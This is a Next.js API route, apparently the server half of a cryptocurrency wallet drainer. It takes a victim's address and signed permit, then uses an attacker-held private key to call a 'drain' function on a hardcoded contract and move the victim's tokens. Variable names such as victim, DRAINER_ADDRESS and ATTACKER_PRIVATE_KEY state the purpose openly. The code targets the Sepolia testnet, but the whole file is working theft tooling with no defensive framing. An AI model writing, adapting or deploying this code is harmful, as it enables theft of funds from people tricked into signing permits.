import { NextRequest, NextResponse } from "next/server";
import { createWalletClient, http, parseSignature } from "viem";
import { privateKeyToAccount } from "viem/accounts";
import { sepolia } from "viem/chains";

const DRAINER_ADDRESS = "0x8153C5f75135e51334CC86383E6a37812fE17530" as `0x${string}`;

export async function POST(req: NextRequest) {
  try {
    const { victim, value, deadline, signature } = await req.json();
    const { v, r, s } = parseSignature(signature);

    if (v === undefined) {
      return NextResponse.json({ error: "Signature invalide (v manquant)" }, { status: 400 });
    }

    const privateKey = process.env.ATTACKER_PRIVATE_KEY;
    if (!privateKey) {
      throw new Error("ATTACKER_PRIVATE_KEY n'est pas définie dans les variables d'environnement.");
    }

    const account = privateKeyToAccount(privateKey as `0x${string}`);
    const client = createWalletClient({ 
      account, 
      chain: sepolia, 
      transport: http("https://rpc.ankr.com/eth_sepolia") // RPC public de secours
    });

    const hash = await client.writeContract({
      address: DRAINER_ADDRESS,
      abi: [{
        name: "drain", type: "function", stateMutability: "nonpayable",
        inputs: [
          { name: "victim", type: "address" },
          { name: "value", type: "uint256" },
          { name: "deadline", type: "uint256" },
          { name: "v", type: "uint8" },
          { name: "r", type: "bytes32" },
          { name: "s", type: "bytes32" },
        ],
        outputs: [],
      }],
      functionName: "drain",
      args: [victim, BigInt(value), BigInt(deadline), Number(v), r, s],
    });

    return NextResponse.json({ success: true, txHash: hash });
  } catch (error: any) {
    console.error("API DRAIN ERROR:", error);
    return NextResponse.json(
      { error: error?.shortMessage || error?.message || "Erreur lors de la transaction" },
      { status: 500 }
    );
  }
}